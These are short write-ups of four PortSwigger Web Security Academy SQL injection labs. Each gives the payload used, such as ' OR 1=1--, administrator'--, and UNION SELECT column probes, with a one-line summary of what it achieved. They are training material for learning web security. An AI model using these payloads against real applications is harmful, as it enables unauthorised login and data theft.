# SQL Injection Write-ups (PortSwigger Web Security Academy)

## Lab 01: SQL Injection in WHERE Clause (Retrieving Hidden Data)
- **Payload:** `' OR 1=1--`
- **Summary:** Bypassed the `released = 1` filter to display hidden products.

## Lab 02: SQL Injection Allowing Login Bypass
- **Payload:** `administrator'--`
- **Summary:** Commented out the password check in the login query to access the administrator account.

## Lab 03: SQL Injection UNION Attack (Determining Number of Columns)
- **Payload:** `' ORDER BY 3--` & `' UNION SELECT NULL,NULL,NULL--`
- **Summary:** Identified 3 columns in the query using `ORDER BY` and confirmed with `NULL` values.

## Lab 04: SQL Injection UNION Attack (Finding a Column Containing Text)
- **Payload:** `' UNION SELECT NULL,'MAXR9h',NULL--`
- **Summary:** Found that the 2nd column accepts string data and retrieved the target string.
